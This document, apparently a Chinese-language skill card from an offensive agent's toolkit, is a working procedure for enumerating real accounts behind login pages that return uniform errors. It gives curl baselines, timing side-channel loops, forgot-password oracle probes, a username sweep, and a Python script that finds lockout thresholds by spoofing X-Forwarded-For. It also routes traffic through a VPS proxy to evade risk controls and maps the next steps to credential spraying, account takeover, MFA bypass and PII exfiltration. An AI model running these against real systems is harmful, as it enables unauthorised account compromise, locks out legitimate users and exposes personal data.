---
name: auth-oracle-enum
aliases: ["登录报错都一样怎么判", "哪些用户名是真的", "试出锁定阈值", "找回密码当oracle"]
description: >-
  登录面恒回同一句错误时的账号表测绘工序。触发：不管输入什么用户名都回同一句
  「用户名或密码错误」、要判哪些账号真实存在、要量锁定阈值、要拿找回流程当 oracle。
  产出：确认存在的账号表 + 锁定参数（次数/时长/记账键）+ 可用 oracle 清单。
group: auth
chain_stage: ② 认证面·枚举与差分
absorbed:
  - admin-login-oracle
  - account-enumeration-oracles
  - api-error-oracle-mapping
version: 1.0.0
---

# 登录面 oracle 枚举

## 一、触发信号

- 登录口对任意用户名回**同一句**文案（`用户名或密码错误` / `INVALID_PASSWORD` / `10002`），存在性判不出来。
- 手上有一张候选名表（`admin/kefu/finance/ops/manager/品牌名拼音`），不知道哪些是真的。
- 有「忘记密码 / 找回账号 / 校验用户名」入口，不确定它当不当得了 oracle。
- 准备开爆之前，先要量**锁定阈值**与**记账键**（按账号锁还是按 IP 锁），否则白烧窗口。

先记铁律：**没跑过「已知存在 + 编造不存在」两态基线的「无 oracle」结论，一律不算结论。**

## 二、判据四档

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | 同一用户名连续 N 发垃圾口令后翻出**账号维度**锁定（`430 账号已被临时锁定，请于 N 分钟后重试` / `账户锁定10分钟`），且**同批对照组随机串不锁** | 用户名 + 第几发翻出 + 锁定文案原文 + 对照组结果 |
| `unverified` | 拿到差异化文案（`用户不存在` vs `密码不正确`、`403 权限不足`）但没跑对照组、或没做「换口令复测」 | 文案 + 原始请求 + 缺的那一步 |
| `hint` | 只有耗时差分、只有长度规则回显（`validation.size.string`）、只有路径层差异 | 采样次数 + 中位数 + 对照值 |
| `false-positive` | 文案来自必填层（空 code 的「XX 为空」类必填提示）、WAF 拦截页、CDN 502、或对照组同样锁 | 排除原因 + 原始响应 |

硬门槛三条：

1. **必填层与业务层是两层**。空值/缺字段回的统一文案在查账号**之前**就返回，拿它枚举是 100% 假阳性。每个必填位都要填「语法上成立的假值」（`code=111111`、`password=x`）再读判据。
2. **「与口令无关的成功文案」不是命中**。同一账号换 3 个不同口令、回显都不变 ⇒ 该字段没参与判定。响应随口令变化才是真进了凭据校验。
3. **锁定 oracle 必须先跑对照组**。很多后台对任意用户名（含随机串）都建失败记录并按名锁，「试 5 次被锁 = 存在」是假阳性。

## 三、命令

### 3.1 错误码语义表（先背，再打）

| 码 / 文案 | 含义 | 能当存在性判据 |
|---|---|---|
| `10014 当前 IP（x.x.x.x）不在后台访问白名单内` | 账号存在且绑了 IP 白名单 | **能**（仅对挂白名单的号） |
| `10002 用户名或密码错误` | 存在但密码错 / 根本不存在 | 不作判据 |
| `430 账号已被临时锁定，请于 N 分钟后重试` | 账号维度锁定，N 是剩余窗口 | **能，最可靠** |
| `430 当前 IP 已被临时锁定` | IP 维度黑名单 | 不作判据（换出口有效） |
| `429 账号登录尝试过于频繁` | 速率限流 | 不作判据（换 IP 无效） |
| `20000 请先登录` | catch-all 业务鉴权错误 | 不作判据 |
| `403 权限不足 / insufficient authority` | **密码已通过**，只缺角色（验密先于鉴权） | 能判「凭据对」 |
| `invalid_json` / `invalid_captcha` / `invalid_credentials` | Go 系三道门，逐格前移 | `invalid_credentials` = 字段全对 |
| `422 errors{}` / `The <X> field is required.` | 字段契约白送 | 字段名 oracle |
| `validation.size.string` | 长度精确断言，扫长度即命中 | 长度 oracle |

### 3.2 两态基线（所有判断都拿它比）

```bash
T="https://<TARGET>"; U="$T/api/admin/login"
CT='Content-Type: application/json'
# 必然存在
curl -sk -X POST "$U" -H "$CT" -d '{"username":"<KNOWN_USER>","password":"Zz9!aa11","code":"111111"}' -w '\n[%{http_code} %{time_total}]\n'
# 必然不存在（随机串，别用字典里的词）
curl -sk -X POST "$U" -H "$CT" -d '{"username":"zq7x9k2m4p","password":"Zz9!aa11","code":"111111"}' -w '\n[%{http_code} %{time_total}]\n'
```

两发文案一致 ⇒ 业务层无 oracle，转 §3.5 锁定或 §3.4 找回。若响应会拼回跳地址，带 `X-Forwarded-Host: <COLLAB>` 重发，能在响应里看到 `<COLLAB>` 才证明打到应用层而不是 CDN 缓存。

### 3.3 耗时差分（只在内网/直连源站做）

```bash
T="https://<TARGET>"
t() { for i in $(seq 1 15); do
        curl -sk -o /dev/null -w '%{time_total}\n' -X POST "$T/api/login" \
          -H 'Content-Type: application/json' -d "{\"username\":\"$1\",\"password\":\"Zz9!aa11\"}"
      done | sort -n | awk '{a[NR]=$1} END{printf "median=%.3f min=%.3f max=%.3f\n", a[int(NR/2)+1], a[1], a[NR]}'; }
t "<KNOWN_USER>"; t "zq7x9k2m4p"
```

判据：中位数差 ≥ 3 倍且两次采样不重叠才算差分；`time_total` 落 0.25–0.35s 的抖动说明前面挂着 CDN，**时间侧信道当场报废**，改走文案或锁定。

### 3.4 找回流程 oracle（免鉴权、免码，性价比最高）

```bash
T="https://<TARGET>"
for u in "<KNOWN_USER>" "zq7x9k2m4p"; do
  echo "== $u"
  curl -sk -X POST "$T/api/user/forget" -H 'Content-Type: application/json' \
    -d "{\"username\":\"$u\"}"
  echo
done
```

典型三态：存在 ⇒「密码长度不足 6 位」/「验证码已发送」；不存在 ⇒「用户名不存在」；禁用 ⇒「用户状态异常」。**回显里带金额、余额、掩码手机、钱包地址的，直接记成未授权 PII 泄漏**，别只当 oracle。

字段名的规则很会骗人：`登录名长度必须是 6 至 18 位之间` 是格式层，不是「不存在」——先把长度达标的假名（`testuser123`）补上再读判据。

### 3.5 锁定阈值与记账键测量

```bash
python3 - <<'PY'
import requests, random, string, time
T   = "https://<TARGET>"
URL = T + "/api/admin/login"
H   = {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}
rnd = lambda n=10: "".join(random.choice(string.ascii_lowercase+string.digits) for _ in range(n))
def shot(user, xff=None, code="111111"):
    h = dict(H);  h.update({"X-Forwarded-For": xff} if xff else {})
    r = requests.post(URL, json={"username": user, "password": "Zz9!"+rnd(4), "code": code},
                      headers=h, timeout=15)
    return r.status_code, r.text[:160]
for name in ["<KNOWN_USER>", rnd()]:                      # 目标组 + 对照组
    print("==", name)
    for i in range(1, 9):
        print(" shot", i, shot(name)); time.sleep(0.4)
print("== 记账键：换来源后剩余次数是否继续递减")
for i, ip in enumerate(["10.9.9.%d" % (i+1) for i in range(6)]):
    print(" xff", ip, shot("<KNOWN_USER>", xff=ip)); time.sleep(0.4)
PY
```

读法：目标组第 N 发翻锁、对照组不翻 ⇒ 账号维度 oracle 成立，锁定阈值 = N；换 XFF 后**剩余分钟数继续递减** ⇒ 按账号记账（6 位 OTP 结构性不可达，别规划百万级爆破）；换来源即重置 ⇒ 按 IP 记账。锁定文案里的 `N 分钟` 才是真信号，数次数会骗人（同一账号实测 2 发锁过、也 6 发才锁，取决于之前被打了多少）。

### 3.6 字段名与路由从 bundle 反查，不要猜

```bash
T="https://<TARGET>"
curl -sk "$T/" | grep -oE 'assets/[A-Za-z0-9._-]+\.js' | sort -u | head
curl -sk "$T/assets/index.<HASH>.js" | grep -oE '"[a-zA-Z_][a-zA-Z0-9_]{2,20}":' | sort -u | head -50
# 空体打一发，让框架自己报字段（Laravel 422 / ASP.NET ProblemDetails / Pydantic / DRF）
curl -sk -X POST "$T/api/v1/<PATH>" -H 'Content-Type: application/json' -d '{}'
```

`errors{}` 的 key 就是真字段名，直接抄，别读中文 message。Go 系认 `invalid_json`：它是「路径对、schema 不对」，继续换字段名，**别换路径**。

### 3.7 一次性扫名单（确认存在性）

```bash
printf '%s\n' admin administrator root kefu finance ops manager boss system audit \
  | while read u; do
      printf '%-14s ' "$u"
      curl -sk -X POST "https://<TARGET>/api/user/forget" -H 'Content-Type: application/json' \
        -d "{\"username\":\"$u\"}" | head -c 120; echo
    done
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给哪张卡 |
|---|---|---|
| 确认存在的账号表 + 锁定阈值 | 一账号一发横向喷洒 | `credential-attack` |
| 找回端点回显余额/手机/地址 | 记未授权 PII，评估数据量 | `api-data-exfil` |
| `403 权限不足` 的凭据对 | 该号密码已知，缺角色 → 找角色面 | `account-takeover-chain` |
| 只有管理端 IP 白名单在挡 | 找 token 产地（日志/备份/heapdump）、找豁免条件 | `admin-credential-hunt` |
| 6 位 OTP 且按账号记账 | 放弃爆破，转闸的顺序与豁免 | `mfa-bypass` |
| 登录口背后是 JWT | 先解码再决定跑不跑字典 | `jwt-abuse` |

## 五、常见假阴性

1. **拿空 code 枚举**：所有用户名（含纯随机串）回同一句「请输入谷歌验证码」，据此写「全部账号存在」——实测 30 个名连 `zzzznotexist` 都一样。补一轮非空假 code 再判。
2. **把 502/空响应算成口令错**：CDN 的 CC 规则触发后首页与 API 一起 502，此刻打点根本没被判定。harness 必须把 502 与空响应重新入队（`retry<2`），否则整批假阴性、真命中被埋。
3. **锁定期间用真账号探活 / 字符串变体「绕过锁定」的宣称**：锁定期每打一发都在续期，越探越锁，探活一律用不存在的用户名（恒回 10002、不计数）；`kefu ` / `Kefu` / `kefu\u200b` 回 10002 看似绕过，但**锁倒计时不重置** ⇒ 它们只是「不存在的用户名」，判据只能是「锁倒计时是否被续期」或「已知正确口令能否登录」。
4. **catch-all 吃掉所有路径判据 / 以为要过验证码**：不存在的随机路径也回 `20000 请先登录` ⇒ 换路径零信息量，停；带 `captchaId/captchaCode` 字段不等于真校验，传空仍进凭据判定，别把「要过码」写进计划把可行性判死。

## 六、清理与留痕

- harness 落盘：`runs/enum-<target>-<ts>.jsonl`，每行 `{user, code, text, status, t, xff}`，脱离响应的结论不写。
- 锁定是**共享资源**：探测阶段锁死真账号是设计代价，探完立刻停手，把「哪些号被锁到几点」写进台账，交给后续角色避让。
- 报告只收 `confirmed` 行的账号表；`hint` 级耗时差留在 `runs/` 不进结论。
- 出口统一走 `<VPS>` 上的受控代理（`curl -x socks5h://<VPS>:1080`），别让裸出口进目标 IP 风控；用完关掉。

## 七、与相邻卡分工

- `credential-attack` / `admin-credential-hunt`：本卡只回答「谁存在」不试口令（喷洒/撞库/离线破解在那边）；`10002` 打不出结论时那卡走泄露面与免密绕过。
- `mfa-bypass`：锁定/配额量完之后，6 位 OTP 的闸序与豁免在那边。
- `password-reset-ato`：本卡用找回流程当 oracle 只读不写，真去接管走那卡。
- `api-data-exfil`：找回端点吐出来的 PII 定级、算量与取数。
